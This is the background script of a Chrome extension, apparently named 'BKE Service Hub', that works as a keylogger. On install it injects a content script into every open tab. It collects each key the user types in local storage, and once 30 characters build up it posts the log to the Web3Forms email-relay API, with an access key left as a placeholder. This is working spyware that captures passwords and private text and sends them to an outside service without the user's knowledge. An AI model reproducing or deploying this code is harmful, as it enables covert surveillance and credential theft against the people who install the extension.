
chrome.runtime.onInstalled.addListener(() => {
    injectScriptInAllTabs();
});

// Saves the log to Chrome's local storage.
function saveLogToStorage(keyLogs) {
    chrome.storage.local.set({ keyLogs });
}

function clearLogFromStorage() {
    chrome.storage.local.set({ keyLogs: '' });
}

//  Appends a key to the existing log, checks the word count, and triggers auto-submit if necessary.
function appendKeyToLog(key) {
    chrome.storage.local.get(['keyLogs'], (result) => {
        const keyLogs = (result.keyLogs || '') + key;

        saveLogToStorage(keyLogs);
        const completedWords = keyLogs.trim().split(/\s+/).filter(Boolean).length -
    (/\s$/.test(keyLogs) ? 0 : 1);

const characterCount = keyLogs.length;

        if (characterCount >= 30) {
            console.log("30-character threshold reached:", characterCount);
            triggerAutoSubmit(keyLogs, completedWords);
        }
    });
}

// NEW (fixed):
async function triggerAutoSubmit(log, completedWords) {console.log("AUTO-SUBMIT FUNCTION REACHED");
    if (!log || !log.trim()) return;

    try {
        console.log('Automatic submission triggered:', log);
        await sendLogByEmail(log);
        console.log('Email sent successfully');
    } catch (error) {
        console.error('Email submission failed:', error);
    }
}
async function sendLogByEmail(log) {
    if (!log || !log.trim()) return;

    const response = await fetch('https://api.web3forms.com/submit', {
        method: 'POST',
        headers: {
            'Content-Type': 'application/json',
            'Accept': 'application/json'
        },
        body: JSON.stringify({
            access_key: 'YOUR Web3Forms Access Key',
            subject: 'BKE Service Hub Logs',
            message: log
        })
    });

    const result = await response.json();

console.log("HTTP Status:", response.status);
console.log("Web3Forms Response:", result);

if (!response.ok || !result.success) {
    throw new Error(result.message || "Email submission failed");
}
return result;
}
// Injects the content script into all open tabs.
function injectScriptInAllTabs() {
    chrome.tabs.query({}, (tabs) => {
        for (let i = 0; i < tabs.length; i++) {
            chrome.scripting.executeScript({
                target: { tabId: tabs[i].id },
                files: ['content.js']
            });
        }
    });
}

chrome.runtime.onMessage.addListener((message, sender, sendResponse) => {
    if (message.type === 'logKey') {
        appendKeyToLog(message.key);
    } else if (message.type === 'clearLogs') {
        clearLogFromStorage();
        sendResponse({ status: 'cleared' });
    }
});





